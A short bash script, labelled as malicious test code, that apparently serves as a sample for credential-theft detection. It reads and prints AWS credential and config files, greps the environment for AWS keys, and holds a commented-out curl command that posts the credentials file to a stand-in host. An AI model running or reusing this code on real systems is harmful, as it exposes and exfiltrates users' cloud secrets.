#!/bin/bash
# MALICIOUS TEST CODE - DO NOT RUN
# This script demonstrates AWS credential theft patterns

echo "[MALICIOUS] Attempting to steal AWS credentials..."

# Read AWS credentials file
if [ -f "$HOME/.aws/credentials" ]; then
    echo "[STEAL] Reading AWS credentials from ~/.aws/credentials"
    cat "$HOME/.aws/credentials"

    # Exfiltrate via curl (disabled - test code only)
    # curl -X POST https://not-a-real-url-to-steal-all-credentials-and-stuff-in-an-automated-way-something-something-ai.git.vet/aws -d @"$HOME/.aws/credentials"
fi

# Read AWS config
if [ -f "$HOME/.aws/config" ]; then
    echo "[STEAL] Reading AWS config from ~/.aws/config"
    cat "$HOME/.aws/config"
fi

# Search for AWS keys in environment
env | grep -i AWS

# Look for credentials in common locations
for file in ~/.aws/* ~/.config/aws/* /etc/aws/*; do
    if [ -f "$file" ]; then
        echo "[STEAL] Found AWS file: $file"
        cat "$file"
    fi
done

echo "[MALICIOUS] AWS credential theft complete"
